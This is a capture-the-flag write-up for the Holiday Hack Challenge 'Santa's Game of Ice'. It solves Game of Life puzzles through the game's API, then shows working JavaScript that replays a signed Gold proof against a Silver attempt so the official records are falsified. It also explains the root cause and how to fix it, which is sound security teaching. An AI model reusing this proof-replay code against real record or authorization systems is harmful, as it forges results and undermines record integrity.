+++
title = 'Santas Game of Ice'
date = 2026-11-20T11:04:40+01:00
draft = true
description = 'Automating Conway’s Game of Life and exploiting a signed proof replay vulnerability in Santa’s Game of Ice.'
summary = 'Three JavaScript solvers, two legitimate performances, and a cross-attempt proof replay that turns a Silver performance into Gold in the Official Records.'
tags = ['HHC2026']
categories = ['Challenge']
showTableOfContents = true
showReadingTime = true
+++

{{< katex >}}

![Chimney Scissorsticks](/characters/santas-game-of-ice-chimneyscissorsticks.png)

## Objective

| Difficulty | Description |
| ---------- | ----------- |
| 3/5 | Chimney Scissorsticks, in front of the pyramid, needs the Toyshop door cleared in Santa's Game of Ice, and has questions about the judges' records while you're at it. |

## NPC mission statement

> Welcome, welcome, to the rink! Chimney Scissorsticks, head judge, scorecards at the ready!
>
> Our first event: the ice from that pyramid has crept all the way over and sealed the Toyshop's front door. Rude choreography.
>
> First, a warm-up routine. Use Winter Magic and Frost Pulses to relight the Toyshop. Then the main event: clear the entrance.
>
> And now, a judge's confession. I've seen Silver performances show up as Gold in the Official Records. The scoreboard says one thing and the record book says another!
>
> Skate the routine, then show the panel exactly how a Silver becomes a Gold. We can't fix a scoring flaw nobody can demonstrate. Pay very close attention to instructions and each assignment’s objective details. They explain important things like how the pond’s water and ice respond to Winter Magic and Frost Pulses.
>
> Judges, raise your cards... it's a perfect ten for enthusiasm!

## Solution

Santa's Game of Ice initially appears to be a puzzle involving ice blocks, magical interventions, and a rather enthusiastic skating judge. The player must manipulate an ice field to restore the Toyshop's lights and clear its entrance.

However, Chimney Scissorsticks also mentions a suspicious discrepancy in the judges' records: Silver performances have somehow been recorded as Gold.

That observation is the key to the challenge.

The ice puzzles introduce the game's mechanics and grading system. The actual security objective is to demonstrate how an authentic Silver performance can acquire an illegitimate Gold entry in the Official Records.

I approached the challenge by examining the JavaScript application, reproducing its underlying simulation, and automating the necessary performances. Once I had a legitimate Gold result and a separate Silver result, I investigated how the application submitted grades to the server.

The resulting vulnerability was a **cross-attempt proof replay**, allowing a valid Gold qualification proof to be reused when registering a different attempt.

### Initial observations

Opening the challenge presents an interactive ice field and several objectives involving Winter Magic and Frost Pulses.

![Santa's Game of Ice interface](/images/santas-game-of-ice-1.png)

The rules are based on *Conway's Game of Life*, a cellular automaton in which each cell is either alive or dead. The next generation is calculated from the state of the eight surrounding cells.

The familiar rules are:

- A dead cell becomes alive if it has exactly three living neighbours.
- A living cell survives if it has two or three living neighbours.
- All other living cells die.

These rules are commonly described as **B3/S23**, where B3 represents birth with three neighbours and S23 represents survival with two or three neighbours.

The game uses a finite grid, meaning cells outside the board are treated as dead.

A Frost Pulse advances the simulation by one generation. Winter Magic allows the player to change the state of a cell before that generation is calculated.

The player therefore has some control over the evolution of the field, but the number of permitted changes is limited.

The initial training assignment requires the player to restore four Toyshop lights. The main assignment then requires clearing four ice blocks from the entrance while leaving the entire field in a stable state.

The grading system introduces another constraint:

| Grade | Winter Magic Changes |
| --- | --- |
| Gold | 3 or fewer |
| Silver | 4–5 |

The main assignment permits a maximum of five changes and sixteen Frost Pulses.

A successful performance is consequently determined by both the final state of the simulation and the number of interventions required to reach it.

The challenge also distinguishes between **Activity**, which represents the actual performance, and **Official Records**, where the judges store the result.

That distinction becomes essential later.

### Investigation

#### Examining the JavaScript application

I began by examining the resources loaded by the application:

`https://santas-ice.2026.holidayhackchallenge.com`

The main application logic was contained in:

```text
/static/toyshop.bundle.js
```

Unlike some of the other Holiday Hack Challenge minigames, this application did not use Phaser or another obvious game engine.

Instead, it was implemented in vanilla JavaScript.

The bundle was also obfuscated. Function names and string references had been replaced with generated identifiers, making direct inspection more difficult.

The opening section contained a string decoder similar to:

```javascript
function _0x2e3e(index, key) {
    // Resolve an encoded string from the
    // application's obfuscated string table.
}
```

The original implementation was more complicated, but the purpose was straightforward: hide meaningful strings behind dynamically resolved references.

For this investigation, I did not need to reconstruct the entire application.

I concentrated on identifying the rules of the simulation, the state transitions, and the communication between the browser and the backend.

#### Understanding the game state

Examining the application revealed a REST API that maintained the assignments, attempts, board states, and official results.

The most relevant endpoints were:

| Method | Endpoint | Purpose |
| --- | --- | --- |
| GET | `/api/overview` | Retrieve assignments and overall progress |
| GET | `/api/attempts/{id}` | Retrieve the board and current attempt |
| POST | `/api/attempts/{id}/pulse` | Apply Winter Magic and advance one generation |
| POST | `/api/attempts/{id}/restart` | Start a new attempt |
| POST | `/api/attempts/{id}/record-training` | Record the training result |
| POST | `/api/attempts/{id}/qualify` | Request a signed qualification proof |
| POST | `/api/attempts/{id}/official-record` | Submit a proof for an official result |

The browser could retrieve an assignment directly:

```javascript
const overview = await (
    await fetch("/api/overview")
).json();

console.log(overview.assignments);
```

Each assignment exposed its current attempt identifier, allowing the full state to be retrieved:

```javascript
const assignment = overview.assignments.find(
    a => a.assignment_key === "clear-the-toyshop-entrance"
);

const response = await fetch(
    `/api/attempts/${assignment.latest_attempt_id}`
);

const state = await response.json();

console.log(state);
```

The response provided the information required to reproduce the simulation locally, including:

- Board dimensions and living-cell coordinates.
- The ruleset, identified as `finite-b3-s23-v1`.
- Coordinates where Winter Magic was permitted.
- Protected cells and objective constraints.
- Maximum generation count and edit budget.
- Current generation, revision, and qualification status.

The grid measured **16 × 13 cells**, with coordinates represented as `[x, y]` pairs.

An especially useful field was `board_fingerprint`, which allowed an automated script to verify that it was operating on the expected initial board.

This mattered because the solutions were derived for specific starting configurations. Applying the same sequence to a different board could produce entirely different results.

#### Automating Frost Pulses

The application sends Winter Magic changes and Frost Pulses through the same endpoint.

A typical request resembles:

```http
POST /api/attempts/{id}/pulse
Content-Type: application/json
X-CSRF-Token: <session token>
```

With a JSON body:

```json
{
    "revision": 0,
    "edit": {
        "x": 5,
        "y": 8,
        "alive": true
    }
}
```

The `edit` object describes the cell to modify before advancing the simulation.

If no edit is required, the request contains only the current revision:

```json
{
    "revision": 1
}
```

The revision is important. Each successful operation advances the attempt's state, so the next request must use the revision returned by the server.

Rather than hardcoding revision numbers, the automated scripts retrieve the updated attempt after every Frost Pulse.

The basic implementation is:

```javascript
for (const move of moves) {
    await api(`${base}/pulse`, {
        revision: state.attempt.revision,
        ...(move ? { edit: move } : {})
    });

    state = await api(base);
}
```

This allowed the full puzzle to be executed programmatically without interacting with the ice field using the mouse.

The next task was finding the correct sequence of changes.

#### Solving the cellular automaton

Because the ruleset and initial board were available, I could reproduce the evolution of the ice field outside the browser.

For each generation, the state of a cell is determined by:

$$
s_{t+1}(x,y)=
\begin{cases}
1 & \text{if } n=3 \\
1 & \text{if } s_t(x,y)=1 \land n=2 \\
0 & \text{otherwise}
\end{cases}
$$

Here, \(s_t(x,y)\) is the current cell state and \(n\) is the number of living neighbours.

A stable field satisfies:

$$
S_{t+1}=S_t
$$

In other words, advancing the simulation produces no changes.

By simulating candidate interventions locally, it was possible to identify sequences that satisfied each assignment's objectives without spending attempts on the server.

This produced three useful sequences: one for training, one for Gold, and one for Silver.

### Relight the Toyshop

The training assignment requires four Toyshop lights to be lit and the field to become stable within seven Frost Pulses.

The allowed budget is five Winter Magic Changes.

I found a solution using three changes and five pulses:

| Frost Pulse | Cell | Action |
| --- | --- | --- |
| 1 | `(5,8)` | Make alive |
| 2 | `(7,8)` | Make dead |
| 3 | `(4,4)` | Make alive |
| 4 | — | No change |
| 5 | — | No change |

The resulting field contained two stable Game of Life structures: a six-cell beehive and a four-cell block.

The Toyshop had four illuminated cells in the required region, and the entire field was settled.

I created the first automation script:

**`01-relight-toyshop.js`**

Its move sequence is represented directly in JavaScript:

```javascript
const moves = [
    { x: 5, y: 8, alive: true },
    { x: 7, y: 8, alive: false },
    { x: 4, y: 4, alive: true },
    null,
    null
];
```

The script retrieves the current attempt through `/api/overview`, verifies the starting generation and board fingerprint, then submits each pulse.

After the fifth pulse, it checks the server's objective flags:

```javascript
const goal = state.attempt.goal;

if (
    !goal.stable ||
    !goal.habitat_ok ||
    !goal.qualified
) {
    throw new Error("Training objective not met.");
}
```

When the server confirms that the objectives are satisfied, the script records the training result:

```javascript
await api(`${base}/record-training`, {
    revision: state.attempt.revision
});
```

This is important because the training assignment uses a different recording endpoint from the graded assignment.

The server confirmed that the training was recorded, unlocking **Clear the Toyshop Entrance**.

![The script in action](/images/santas-game-of-ice-2.png)

### Clear the Toyshop Entrance – Gold

The second assignment was more interesting.

The player must clear four protected cells at the Toyshop entrance and leave the entire ice field stable before the sixteenth Frost Pulse.

To earn Gold, the player must use no more than three Winter Magic Changes.

The protected cells were located at:

```javascript
[
    [14, 4],
    [13, 5],
    [15, 5],
    [14, 6]
]
```

These initially formed a stable pattern.

Simply advancing the simulation would not remove them. The pattern had to be disturbed indirectly through changes made within the permitted Winter Magic region.

The locally calculated solution required just two changes:

| Frost Pulse | Cell | Action |
| --- | --- | --- |
| 1 | `(6,5)` | Make alive |
| 2 | `(7,7)` | Make dead |
| 3–13 | — | No change |

After thirteen pulses, the protected cells were empty and the remaining population had settled into a stable four-cell block.

This met both requirements: a clear entrance and a stable field.

![Gold performance in Santa's Game of Ice](/images/santas-game-of-ice-2.png)

I implemented the solution in the second script:

**`02-clear-entrance-gold.js`**

The move sequence was:

```javascript
const moves = [
    { x: 6, y: 5, alive: true },
    { x: 7, y: 7, alive: false },
    ...Array(11).fill(null)
];
```

After completing the thirteen pulses, the script verified the result:

```javascript
const attempt = state.attempt;

if (
    !attempt.goal.entrance_clear ||
    !attempt.goal.stable ||
    !attempt.goal.qualified ||
    attempt.edits_used !== 2 ||
    attempt.earnable_grade !== "Gold"
) {
    throw new Error("Gold objective not met.");
}
```

The server accepted the solution and classified the performance as Gold.

The next step was to register the result in Official Records.

#### Understanding qualification proofs

The normal recording procedure consists of two requests.

First, the client asks the server to qualify the completed attempt:

```javascript
const qualified = await api(
    `${base}/qualify`,
    { revision: attempt.revision }
);
```

The server returns a `proof` value.

This proof is a signed, compressed token containing claims about the qualification result.

The decoded claims include information such as:

```json
{
    "assignment": "clear-the-toyshop-entrance",
    "fixture_version": "toyshop-entrance-field-v1",
    "ruleset": "finite-b3-s23-v1",
    "objective_outcome": {
        "assignment_objective_met": true,
        "field_settled": true
    },
    "grade": "Gold",
    "purpose": "official-record-grade"
}
```

The full proof also includes additional metadata associated with its issuance.

The token's signature is important: modifying the encoded claims directly would invalidate the signature.

However, a valid signature does not automatically mean that the proof is being used in the correct context.

The second request submits the proof to Official Records:

```javascript
await api(`${base}/official-record`, {
    revision: attempt.revision,
    proof: qualified.proof
});
```

For the legitimate Gold performance, both requests referred to the same attempt.

The server accepted the proof and created an Official Record with grade `Gold`.

At this point, we had a valid Gold performance and a signed Gold qualification proof.

That was exactly what we needed for the next phase.

### Demonstrating the Silver-to-Gold vulnerability

The NPC's statement was quite explicit:

> I've seen Silver performances show up as Gold in the Official Records.

A legitimate Gold performance was therefore not enough to solve the challenge.

We needed to produce a separate performance that qualified for Silver, then demonstrate that Official Records could be made to contain Gold for that same attempt.

The third script automates this entire process:

**`03-silver-to-gold.js`**

#### Creating a legitimate Silver performance

I started a new attempt using the application's restart functionality.

The initial board was identical to the one used for the Gold solution, but the new attempt had a different identifier.

The Silver sequence added two more interventions:

| Frost Pulse | Cell | Action |
| --- | --- | --- |
| 1 | `(6,5)` | Make alive |
| 2 | `(7,7)` | Make dead |
| 3 | `(3,4)` | Make dead |
| 4 | `(4,6)` | Make alive |
| 5–13 | — | No change |

This produced a stable field with the Toyshop entrance cleared, but required four Winter Magic Changes.

The server correctly classified the result as Silver.

The move sequence was:

```javascript
const moves = [
    { x: 6, y: 5, alive: true },
    { x: 7, y: 7, alive: false },
    { x: 3, y: 4, alive: false },
    { x: 4, y: 6, alive: true }
];
```

The script explicitly verifies the server's assessment before attempting any manipulation:

```javascript
const a = silver.attempt;

if (
    !a.goal.entrance_clear ||
    !a.goal.stable ||
    !a.goal.qualified ||
    a.edits_used !== 4 ||
    a.earnable_grade !== "Silver"
) {
    throw new Error(
        "Server did not confirm Silver."
    );
}
```

This check matters because we needed evidence that the actual performance was Silver. Merely changing a label in the browser would not demonstrate the intended vulnerability.

#### Replaying the Gold proof

Having retained the earlier Gold attempt, I requested a fresh Gold qualification proof from the server.

```javascript
gold = await getAttempt(gold.attempt.id);

const qualified = await api(
    `${url(gold.attempt.id)}/qualify`,
    {
        revision: gold.attempt.revision
    }
);

const goldProof = qualified.proof;
```

Ordinarily, this proof should only be accepted in the context for which it was issued.

Instead, I submitted it to the Official Records endpoint for the separate Silver attempt.

The critical request was:

```javascript
const submission = await api(
    `${url(silverId)}/official-record`,
    {
        revision: silver.attempt.revision,
        proof: goldProof
    }
);
```

Notice the mismatch:

- The **URL** identifies the Silver attempt.
- The **revision** belongs to the Silver attempt.
- The **proof** was issued for the Gold attempt.

The signed proof itself was not modified.

The server accepted the request.

This was the vulnerability.

#### Verifying the integrity violation

A successful HTTP response alone would not have been sufficient evidence.

I retrieved the Silver attempt's state again and examined its Official Records.

The script searched for an official Gold record targeting the Silver attempt:

```javascript
const verified = await getAttempt(silverId);

const matching = (
    verified.official_records || []
).find(record =>
    record.target_attempt_id === silverId &&
    record.grade === "Gold"
);

if (!matching) {
    throw new Error(
        "Gold was not recorded for the Silver attempt."
    );
}
```

The result confirmed that the server had recorded Gold for an attempt whose actual performance qualified only for Silver.

![Silver performance recorded as Gold](/images/santas-game-of-ice-3.png)

The relevant Official Records contained two Gold entries:

```json
[
    {
        "grade": "Gold",
        "id": "8ae7e6ae8ed446ca838cca9e3c83faad",
        "target_attempt_id": "705f8cc2b0c44c7dbbfe9555a763f0bf"
    },
    {
        "grade": "Gold",
        "id": "8bc707be377a48fa8289759afed39554",
        "target_attempt_id": "b7e1e96f34224d9d91203fc230690811"
    }
]
```

The first entry was the legitimate Gold performance.

The second was the manipulated record for the Silver performance.

The discrepancy can be expressed simply:

| Property | Actual Silver attempt | Official Record |
| --- | --- | --- |
| Winter Magic Changes | 4 | — |
| Earned grade | Silver | Gold |
| Attempt ID | `b7e1e96f…` | `b7e1e96f…` |
| Record integrity | Contradiction | Confirmed |

The server subsequently reported:

```text
Workshop Integrity contradiction recorded
```

The completion data also identified the basis of the finding:

```text
Silver Activity and Gold Official Record
for the same attempt
```

This was not a visual inconsistency created by manipulating the page.

It was an inconsistency in the server's own stored results.

![Validating Silver and Gold](/images/santas-game-of-ice-4.png)

### Root cause analysis

The vulnerability is best described as a **cross-attempt proof replay**.

The application issued a signed qualification proof for a legitimate Gold performance. The proof's integrity was protected cryptographically, but the server accepted it when it was submitted in the context of a different attempt.

In other words, the proof was valid, but its use was not adequately bound to the resource being updated.

The sequence was:

{{< mermaid >}}
sequenceDiagram
    participant C as Browser / Solver
    participant S as Game Server
    participant R as Official Records

    Note over C,S: Legitimate Gold attempt
    C->>S: Complete Gold (2 edits)
    S-->>C: Grade: Gold
    C->>S: POST /GoldAttempt/qualify
    S-->>C: Signed Gold proof
    C->>R: POST /GoldAttempt/official-record
    R-->>C: Gold recorded

    Note over C,S: Separate Silver attempt
    C->>S: Complete Silver (4 edits)
    S-->>C: Grade: Silver

    Note over C,R: Cross-attempt proof replay
    C->>R: POST /SilverAttempt/official-record + Gold proof
    R-->>C: Gold recorded for Silver attempt

    Note over S,R: Activity: Silver / Official Record: Gold
{{< /mermaid >}}

The underlying issue is not that the signature can be forged. We did not forge a signature or modify the proof's contents.

Rather, the server trusted a valid proof without sufficiently enforcing that it belonged to the attempt being recorded.

A robust implementation should bind the proof to the specific attempt and relevant state.

For example, a qualification token could incorporate an attempt identifier, the expected revision, and a digest of the qualified state. The recording endpoint must then validate those claims against the target attempt.

It should also prevent inappropriate proof reuse.

The general principle is straightforward:

**Cryptographic authenticity is not equivalent to authorization for a particular operation.**

A signed statement can be authentic while still being applied to the wrong object.

In this case, that distinction allowed a Silver performance to become Gold in the official record book.

### Automating the complete solution

I separated the final solution into three JavaScript files, each responsible for one stage of the challenge.

| Script | Purpose | Result |
| --- | --- | --- |
| `01-relight-toyshop.js` | Solve and record the training assignment | 3 edits, 5 pulses |
| `02-clear-entrance-gold.js` | Complete and record a legitimate Gold performance | 2 edits, 13 pulses |
| `03-silver-to-gold.js` | Complete a Silver performance and replay the Gold proof | 4 edits, Silver recorded as Gold |

Each script uses the same general safeguards:

- Retrieve the active attempt through the API rather than using hardcoded attempt identifiers.
- Validate the expected starting board.
- Use the latest server revision for every state-changing request.
- Verify the actual objective and grade before proceeding.
- Confirm the final result using server-side records.

The scripts can be executed in sequence directly from Chrome Developer Tools.

First, start **Relight the Toyshop** in the game and run `01-relight-toyshop.js`.

After the training has been recorded, start **Clear the Toyshop Entrance** and run `02-clear-entrance-gold.js`.

Finally, run `03-silver-to-gold.js`. It starts a separate Silver attempt, retrieves a valid Gold proof from the retained Gold attempt, submits the proof against the Silver attempt, and verifies the resulting discrepancy.

The third script also reports the workshop integrity status and challenge completion information.

The complete source files are available alongside this writeup:

- [01 – Relight the Toyshop](/resources/santas-game-of-ice/01-relight-toyshop.js)
- [02 – Clear the Toyshop Entrance: Gold](/resources/santas-game-of-ice/02-clear-entrance-gold.js)
- [03 – Silver to Gold: Proof Replay](/resources/santas-game-of-ice/03-silver-to-gold.js)

### Final result

The automated solution successfully completed all the necessary stages of Santa's Game of Ice.

The training assignment was recorded, a legitimate Gold performance was entered into Official Records, and a second performance was correctly classified by the server as Silver.

By replaying the signed Gold proof against the Silver attempt, the server created an Official Record containing Gold for that same Silver performance.

This produced the exact contradiction described by Chimney Scissorsticks.

![Santa's Game of Ice challenge completed](/images/santas-game-of-ice-4.png)

The application confirmed:

```text
Challenge complete.
```

The final completion status required one additional interaction: the application's **Poll** button had to be used to obtain HHC confirmation after the workshop registered the integrity contradiction.

This distinction is worth noting. The security objective had already been satisfied, but the Holiday Hack Challenge objective list did not immediately reflect that completion.

The investigation ultimately involved two separate technical problems.

The first was a cellular automaton puzzle. By reproducing the Game of Life rules locally, I could calculate valid move sequences and execute them deterministically through the game's API.

The second was a server-side integrity flaw. A valid cryptographic proof issued for one attempt could be submitted when recording a different attempt, resulting in a mismatch between actual activity and the official grade.

The latter was the real security finding.

The judges were right to be suspicious.

The scoreboard could say Silver, the record book could say Gold, and both records could exist on the same server.

It turns out that a perfect ten is considerably easier to achieve when you bring someone else's scorecard.

## NPC closing words

> The judges have noticed a lot of practice laps! Remember, folks, the scoreboard is only the show.
>
> It's the record book that counts. Check what the judges wrote down, not what the crowd saw!
>
> And the crowd goes wild! The door is clear, the Toyshop is glowing, and you caught the records fibbing!
>
> The panel awards you... Gold. A real one. I checked the record book twice.
>
> Scores are official, records are honest, and the Zamboni elves are on standby. The pyramid keeps icing the rink, though. Encore performances may be required.
>
> Judges, a ruling from the bench: check the request that gets sent when a performance ends, not just what lights up on your screen.
